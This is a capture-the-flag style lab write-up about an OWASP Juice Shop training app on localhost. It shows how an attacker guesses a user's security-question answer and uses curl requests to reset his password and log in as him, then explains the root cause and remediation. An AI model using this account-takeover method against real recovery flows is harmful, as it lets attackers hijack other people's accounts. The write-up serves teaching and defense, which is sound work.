# A06 — Insecure Design

> Account recovery trusts a security-question answer that anyone can look up — so we reset another user's password without ever knowing the old one.

| | |
|---|---|
| **OWASP Top 10:2025** | A06 — Insecure Design |
| **Juice Shop challenge(s)** | Reset Jim's Password (⭐⭐⭐) |
| **Vulnerability class** | Flawed recovery design (guessable knowledge factor, no rate limit) |
| **Tool used** | `curl` |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
Insecure Design is a flaw in the *concept*, not the code — no amount of clean implementation fixes a bad design. Here the password-recovery flow treats a **static security-question answer** as proof of identity. If that answer is publicly discoverable, the whole recovery mechanism is an open door, and the design makes no attempt to rate-limit or add a second factor.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)). No prior access to the victim account is needed — that's the point.
- Target user: **Jim** (`jim@juice-sh.op`).

## 3. Reconnaissance — how you find it
1. The login page's "Forgot your password?" flow (`/#/forgot-password`) asks for the account email, then displays that user's **chosen security question**. For Jim it is *"Your eldest sibling's middle name?"*.
2. The reset is a single API call — `POST /rest/user/reset-password` with `{email, answer, new, repeat}` — and it returns success purely on a matching answer. No token, no email loop, no throttling.
3. So the only secret protecting Jim's account is the answer to a trivia question.

## 4. Exploitation — step by step

### Step 1 — Find the answer (OSINT)
Jim is themed after *Star Trek* (James T. Kirk). Kirk's eldest sibling is **George Samuel Kirk**, who goes by his middle name — **Samuel**. This is the kind of fact an attacker finds from public profile data; exactly the weakness of knowledge-based recovery.

### Step 2 — Submit the reset with the guessed answer
No old password, no token — just the answer and the new password (twice):
```bash
curl -s -X POST http://localhost:3000/rest/user/reset-password \
  -H 'Content-Type: application/json' \
  -d '{"email":"jim@juice-sh.op","answer":"Samuel","new":"newpass123","repeat":"newpass123"}'
```
Output:
```json
{"user":{"id":2,"username":"","email":"jim@juice-sh.op","password":"8b8c039f78b8e5601b3c28ae5e85a370","role":"customer","isActive":true,...}}
```
The server returns Jim's **updated record** — the password has been changed to `newpass123` (note the new MD5, `8b8c039…`). There was no rate limit and no verification beyond the trivia answer.

### Step 3 — Confirm full account takeover
Log in as Jim with the password *we* just set:
```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"jim@juice-sh.op","password":"newpass123"}' \
  | python3 -c 'import sys,json;print("got token:",bool(json.load(sys.stdin)["authentication"]["token"]))'
# -> got token: True
```
We're in as Jim — complete takeover, solving **Reset Jim's Password**.

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"]=="Reset Jim'\''s Password"])'
```

## Screenshot
![A06 — password reset via weak security question](../screenshots/a06-cli.png)

## 6. Root cause
The recovery flow is *designed* to accept a single, static, publicly-knowable secret as sufficient proof of identity, and it applies no rate limiting or additional verification. The implementation is "correct" — the design is unsafe.

## 7. Impact
Any account whose security answer can be researched or guessed is takeover-able by an unauthenticated attacker, with no lockout to slow brute-forcing of the answer either.

## 8. Remediation
- Drop static security questions as a recovery factor. Use **time-limited, single-use reset tokens** delivered to a verified channel (email/SMS/authenticator).
- Rate-limit and lock the recovery endpoint; alert on repeated attempts.
- Apply secure-by-design / threat-modeling: enumerate how each "proof of identity" can be obtained by an attacker before shipping it.

## References
- OWASP Top 10: A04 Insecure Design
- OWASP Forgot Password Cheat Sheet; CWE-640: Weak Password Recovery Mechanism
